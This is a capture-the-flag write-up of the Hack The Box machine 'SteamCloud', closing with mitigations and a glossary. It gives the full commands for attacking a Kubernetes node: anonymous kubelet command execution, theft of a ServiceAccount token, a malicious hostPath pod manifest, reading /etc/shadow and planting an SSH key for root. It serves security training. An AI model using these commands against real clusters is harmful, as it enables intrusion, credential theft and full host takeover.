---
slug: steamcloud
name: SteamCloud
htb_id: xxx
os: Linux
difficulty: easy
release_date: 2022-02-14
summary: >
  A Linux machine exposing a Kubernetes cluster. The kubelet allows anonymous access to certain API operations. From the nginx container, we retrieve a ServiceAccount token and verify that its RBAC configuration allows us to create pods in the default namespace. We leverage this permission to deploy a pod with a hostPath volume pointing to the host's root filesystem, allowing us to access its files.
cves: []
tags:
  tech:    [kubernetes, minikube, etcd, kubelet, kube-apiserver, nginx]
  vuln:    [anonymous-kubelet, rbac-misconfiguration, hostpath-mount, service-account-token]
  recon:   [port-recon, service-enum, kubernetes-enum, api-enum, nmap-scripts]
  tools:   [nmap, curl, kubeletctl, kubectl]
  privesc: [hostpath-mount, pod-creation, service-account-token]
  post:    [container-escape, host-fs-access]
---

# SteamCloud

## Overview

| Field | Value |
|---|---|
| **Platform** | Hack The Box |
| **Operating System** | Linux |
| **Difficulty** | Easy |
| **Initial Access Vector** | Kubelet API (10250) with anonymous access |
| **Credentials Obtained** | `default` ServiceAccount token |
| **Privilege Escalation** | Creating a pod with `hostPath: /` |
| **Impact** | Access to the node's filesystem and SSH access as root |
| **Key Tools** | nmap, curl, kubeletctl, kubectl |

SteamCloud is a Linux machine exposing a Kubernetes cluster. During enumeration, we identify the common ports used by `kube-apiserver`, `etcd`, and `kubelet`.

After investigating port `10250`, we find that the kubelet allows certain operations to be performed without authentication. This enables us to enumerate pods and execute commands inside the `nginx` container. From there, we retrieve a ServiceAccount token.

Next, we use `kubectl` to inspect the permissions associated with that token. RBAC enumeration confirms that we can create pods in the `default` namespace. We leverage this permission to deploy a pod with a `hostPath` volume that mounts the root of the node's filesystem. Finally, we use this access to read files on the host and obtain SSH access as root.

## Enumeration

We begin by running an `nmap` scan to identify open ports:

```bash
export IP_TARGET=
nmap -sS -n -Pn -vvv -p- --min-rate 5000 -oA scanTcpAllPorts "$IP_TARGET"
```

The options used are:

- `-sS`: performs a TCP SYN scan. It does not complete the TCP three-way handshake.
- `-n`: disables reverse DNS resolution.
- `-Pn`: skips host discovery and treats the target as if it were up.
- `-vvv`: provides more detailed output during the scan.
- `-p-`: scans all TCP ports, from 1 to 65535.
- `--min-rate 5000`: attempts to maintain a sending rate of at least 5,000 packets per second.
- `-oA`: saves the results in normal, XML, and grepable formats.

![nmap-first-scan](../assets/imgs/scanTcpAllPorts.svg)

Next, we run a second scan to identify the services and gather information about their versions:

```bash
nmap -sCV -p22,2379,2380,8443,10249,10250,10256 -oA scanTcpVersionPorts "$IP_TARGET"
```

- `-sV`: attempts to identify the service versions.
- `-sC`: runs NSE scripts from the `default` category.
- `-oA`: saves the output in all three available formats.

![nmap-version-scan](../assets/imgs/scanTcpVersionPorts.svg)

### Certificate Analysis

As we can see, the certificates contain internal names related to Kubernetes, such as `kubernetes.default.svc.cluster.local`.

Publicly trusted certificate authorities cannot issue certificates for internal names that are not globally unique or for reserved private IP addresses. Therefore, the presence of these names in the SAN fields is consistent with the use of a private certificate authority for the cluster [1].

Additionally, the certificate on port `8443` contains the value `DNS:minikubeCA` in its SAN field. Together with the other indicators, this suggests that the cluster may have been deployed using Minikube.

### Scan Results Interpretation

Let's interpret the results we obtained:

| Port | Identified Service | What Nmap Reported | Exact Version? |
|---|---|---|---|
| 22 | SSH | OpenSSH 7.9p1 Debian 10+deb10u2 | Yes |
| 2379 | etcd client (TLS) | ssl/etcd-client? | No, only inferred |
| 2380 | etcd peer (TLS) | ssl/etcd-server? | No |
| 8443 | Kubernetes API Server | Golang net/http server | No |
| 10249 | kube-proxy metrics | Golang net/http server | No |
| 10250 | Kubelet API | Golang net/http server (Go-IPFS...) | No, the initial identification is inconclusive |
| 10256 | kube-proxy healthz | Golang net/http server | No |

> **Note:** Port `10255` was used by the kubelet's read-only endpoint, which is now deprecated. It does not appear in this machine's scan. Ports `10249` and `10256` correspond to `kube-proxy` metrics and health endpoints, respectively.

The scan indicates that we are not dealing with a conventional web server, but rather a machine exposing several Kubernetes components.

Ports `8443`, `10250`, and `2379` are associated with the Kubernetes API, the node agent, and the cluster's storage system. In addition, `kubernetes.default.svc.cluster.local` is an internal DNS name commonly used to identify the API service within the cluster.

Let's review the main components associated with the identified ports:

| Port | Component |
|---|---|
| `2379` (client) | etcd |
| `2380` (peer) | etcd |
| `8443` | kube-apiserver |
| `10249` | kube-proxy metrics |
| `10250` | kubelet |
| `10256` | kube-proxy healthz |

> **NOTE:** At the end of this guide, you will find a glossary covering the main terms used throughout the write-up, along with the references consulted.

We can now send requests to known endpoints to confirm our findings. For this, we will use `curl`, `kubeletctl`, and `kubectl`.

### API Server (8443)

We begin by querying some API endpoints:

```bash
curl -kis https://10.129.96.167:8443/version
curl -kis https://10.129.96.167:8443/api
curl -kis https://10.129.96.167:8443/apis
curl -kis https://10.129.96.167:8443/api/v1/namespaces
```

![curl-version-apiserver](../assets/imgs/curl-version-apiserver.svg)

![curl-api-apiserver](../assets/imgs/curl-api-apiserver.svg)

The request to `/version` returns a successful `200 OK` status and provides version information about the Kubernetes service.

The other requests, however, return a `403` status. This indicates that the server received the requests but does not authorize us to access those resources. The result is consistent with the authorization restrictions configured in Kubernetes through RBAC.

### Enumeration with kubeletctl

Next, we check whether we can send requests to the kubelet, which listens on port `10250`, without providing credentials.

```bash
curl -kIs -X GET https://10.129.96.167:10250/pods
curl -ks https://10.129.96.167:10250/pods -o pods.json
```

The first request allows us to check the endpoint's response. The second retrieves the contents of `/pods` and saves them to `pods.json`.

![curl-kubelet-pods](../assets/imgs/curl-pods-kubelet.svg)

Next, we list the available pods using `kubeletctl`:

```bash
kubeletctl pods -s 10.129.96.167
```

![list-pods](../assets/imgs/pods.list.svg)

> If you encounter issues with the `kubeletctl` configuration, you can try the `--ignoreconfig` option.

Among the identified pods, we find `nginx`, which belongs to the `default` namespace.

We choose this pod because it is an application deployed in the cluster and allows us to check whether the kubelet permits command execution inside its container. We should not assume that a ServiceAccount in the `default` namespace has broad permissions simply because it belongs to that namespace. Its actual permissions depend on the cluster's RBAC configuration [5][6].

We can also automate the process of checking which containers allow command execution by using:

```bash
kubeletctl --server 10.129.96.167 scan rce
```

![scan-rce-pods](../assets/imgs/scan-rce-pods.svg)

The `+` symbol indicates that `kubeletctl` has identified a container in which we can execute commands. In this case, we choose `nginx`.

This check only confirms the ability to execute commands through the kubelet; it does not yet establish which permissions the pod's ServiceAccount has against the Kubernetes API.

## Initial Access / Command Execution

We execute a command inside the `nginx` container:

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /etc/passwd'
```

The values used in the command can be obtained from the pod list:

- `-c`: container name.
- `-p`: pod name.
- `-n`: namespace to which the pod belongs.
- `exec <command>`: command to execute inside the container.

![cat-etc-passwd](../assets/imgs/rce-cat-etc-passwd.svg)

Since we can execute commands inside the container, we will check whether it has the credentials of a ServiceAccount mounted.

In Kubernetes, pods can automatically receive their ServiceAccount credentials. When automatic mounting is enabled, these credentials are typically available at:

```text
/var/run/secrets/kubernetes.io/serviceaccount
```

This path may not be available if automatic credential mounting is disabled or if the pod uses a different configuration [5].

Let's inspect its contents:

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'ls -l /var/run/secrets/kubernetes.io/serviceaccount'
```

![list-secrets](../assets/imgs/ls.secrets.svg)

We find the files `ca.crt` and `token`. The first contains the certificate authority certificate used to validate the API server's certificate, while the second contains the ServiceAccount authentication token.

We copy both files to our working directory:

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /var/run/secrets/kubernetes.io/serviceaccount/token' > token

kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt' > ca.crt
```

> At this point, we can also obtain an interactive shell inside the container and look for the first flag (`user.txt`), provided the file's location and permissions allow us to access it.

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'bash -i'
```

### Permission Enumeration with kubectl

We will now use the retrieved token to authenticate against the API server and inspect the ServiceAccount's permissions.

First, we export the token as an environment variable:

```bash
export TOKEN=$(tr -d '\n' < token)
```

There are two ways to configure `kubectl`.

**1. Creating an authentication context**

We configure the credentials:

```bash
kubectl config set-credentials pwned-user --token="$TOKEN"
```

If we do not have the certificate authority certificate, we can configure the cluster to skip TLS verification:

```bash
kubectl config set-cluster pwned-cluster \
  --server=https://10.129.96.167:8443 \
  --insecure-skip-tls-verify=true
```

If we have the `ca.crt` certificate, it is preferable to use it:

```bash
kubectl config set-cluster pwned-cluster \
  --server=https://10.129.96.167:8443 \
  --certificate-authority=ca.crt \
  --embed-certs=true
```

Next, we create and activate the context:

```bash
kubectl config set-context pwned-context \
  --cluster=pwned-cluster \
  --user=pwned-user

kubectl config use-context pwned-context
```

**2. Using a one-liner**

This is my preferred approach because we do not need to configure a context beforehand. We can provide the server, token, and certificate directly with each request.

For example, to list the pods:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  get pods
```

![pods-200-ok](../assets/imgs/get.pods.kubectl.svg)

The response confirms that we can authenticate against the API server using the retrieved token.

Now, let's enumerate the actions allowed for this ServiceAccount:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  auth can-i --list
```

![list-perm](../assets/imgs/list.auth.namespace.svg)

This output allows us to identify the actions authorized for the identity associated with the token. In our case, we can see that it is allowed to create pods in the `default` namespace.

We can verify this specific permission with:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  auth can-i create pods -n default
```

It is important to distinguish between two things: having RBAC permission to create pods does not automatically mean that we can create pods with any configuration. Admission controls and cluster security policies may also restrict certain volume types or configurations.

On this machine, we will check whether we can create a pod that uses `hostPath` to mount the root of the node's filesystem.

## Accessing the Host Filesystem Through hostPath

We create a file named `evil-pod.yaml` with the following definition:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: foxsploit
  namespace: default
spec:
  containers:
  - name: foxsploit
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /mnt
      name: pwn
  volumes:
  - name: pwn
    hostPath:
      path: /
```

In this configuration, we use a `hostPath` volume pointing to `/`, which is the root of the node's filesystem. Inside the container, this volume will be available at `/mnt`.

This means that paths on the host can be accessed from inside the container using the `/mnt` prefix. For example, the host's `/etc` directory can be accessed through `/mnt/etc`, provided the effective permissions allow us to read its files.

This type of volume represents a significant security risk, especially when untrusted pods are allowed to mount host directories with write access [8].

We apply the manifest:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  create -f evil-pod.yaml
```

We receive the following response:

![create-evil](../assets/imgs/create-evil-pod.svg)

We verify that the pod was created successfully:

```bash
kubeletctl pods -s 10.129.96.167
```

![verify-pod-created](../assets/imgs/verify-pod-created.svg)

The `foxsploit` pod has indeed been created.

This confirms that, on this machine, the RBAC configuration allows us to request pod creation and that the admission controls have not blocked the use of the `hostPath` specified in our manifest.

## Privilege Escalation / Post-Exploitation

We now execute a shell inside the newly created container:

```bash
kubeletctl -s 10.129.96.167 -c foxsploit -p foxsploit -n default exec 'bash -i'
```

Inside the container, the root of the node's filesystem is mounted at `/mnt`.

We can verify our access to the host filesystem:

```bash
id
ls -la /mnt
ls -la /mnt/root
```

The `hostPath` mount gives us access to files on the node. However, the actual access available for each file depends on the process's effective permissions inside the container, the mount configuration, and the security restrictions in place.

In this case, we can read the `root.txt` flag:

```bash
cat /mnt/root/root.txt
```

### Obtaining SSH Access as Root

To obtain SSH access as root, we can add our public key to the root user's `authorized_keys` file on the host.

First, we create the `.ssh` directory if it does not already exist and append our public key:

```bash
mkdir -p /mnt/root/.ssh

echo "ssh-rsa AAAAB3Nza... tu_clave_publica" >> /mnt/root/.ssh/authorized_keys

chmod 700 /mnt/root/.ssh
chmod 600 /mnt/root/.ssh/authorized_keys
```

This operation requires the process to have sufficient permissions to write to the corresponding location in the host filesystem.

We can then connect over SSH:

```bash
ssh root@10.129.96.167
```

This connection will succeed as long as the host's SSH service is available and allows root authentication using public keys.

### Alternative: chroot

Another option is to use `chroot` to start a shell with `/mnt` as its root directory:

```bash
chroot /mnt /bin/bash
```

To execute this command, the process must have the `CAP_SYS_CHROOT` capability, and the mounted filesystem must contain `/bin/bash` and the libraries required to run it [9].

Keep in mind that `chroot` only changes the filesystem root visible to the process. It does not automatically change the process's namespaces or, by itself, turn it into a process running outside the container.

Therefore, this approach allows us to work from a shell that uses the host's filesystem as its root, but it should not be confused with a complete escape from the container.

### Reading Host Files

From inside the container, we can also inspect other files on the node, provided the effective permissions allow it:

```bash
cat /mnt/etc/shadow
ls -la /mnt/root
```

Finally, we clean up the environment by deleting the pod we created:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  delete pod foxsploit
```

In this way, we leveraged anonymous access to the kubelet, a ServiceAccount's credentials, and a permissive RBAC configuration to deploy a pod that mounts the node's filesystem. Using this access, we were able to read files on the host and obtain SSH access as root.

## Mitigation

To prevent this type of attack, the following security measures should be considered:

- Do not expose the kubelet (`10250`) beyond the networks that actually need access to it.
- Disable anonymous kubelet access using `--anonymous-auth=false`.
- Properly configure the kubelet's authentication and authorization mechanisms. Anonymous access should not grant permission to perform sensitive operations [7].
- Apply the principle of least privilege to pod ServiceAccounts.
- Avoid granting pod creation permissions to identities that do not require them.
- Use admission policies to restrict the use of `hostPath` volumes, especially writable mounts of sensitive node directories.
- Avoid running containers as root when it is not necessary, and restrict their Linux capabilities.
- Periodically audit permissions using `kubectl auth can-i --list`.

## Glossary

- **Pod**: the smallest deployable unit in Kubernetes; it contains one or more containers.
- **Kubelet**: an agent running on each node that is responsible for managing pods.
- **kube-apiserver**: the component that exposes the Kubernetes API and allows users and components to interact with cluster resources.
- **etcd**: a key-value database where Kubernetes stores the cluster's state.
- **RBAC**: Role-Based Access Control.
- **ServiceAccount**: an identity used by pods to authenticate against the Kubernetes API.
- **hostPath**: a volume type that mounts a file or directory from the node's filesystem into a pod.
- **Namespace**: a logical division used to organize and isolate resources within a cluster.
- **CAP_SYS_CHROOT**: a Linux capability that allows a process to change its root directory using `chroot`.

---

## References

1. [Certificate Authority/Browser Forum - Internal Names](https://cabforum.org/working-groups/server/internal-names/)
2. [HackTricks - Kubernetes Enumeration](https://cloud.hacktricks.wiki/es/pentesting-cloud/kubernetes-security/kubernetes-enumeration.html)
3. [HackTricks - Container Security](https://hacktricks.wiki/es/linux-hardening/containers-namespaces/container-security/index.html)
4. [Payload Playground - Kubernetes Security Testing](https://payloadplayground.com/blog/kubernetes-security-testing)
5. [Kubernetes - Service Accounts](https://kubernetes.io/docs/concepts/security/service-accounts/)
6. [Kubernetes - RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
7. [Kubernetes - Kubelet Authentication/Authorization](https://kubernetes.io/docs/reference/access-authn-authz/kubelet-authn-authz/)
8. [Kubernetes - Volume Types: hostPath](https://kubernetes.io/docs/reference/storage/volume-types/#hostpath)
9. [Linux man-pages - capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)
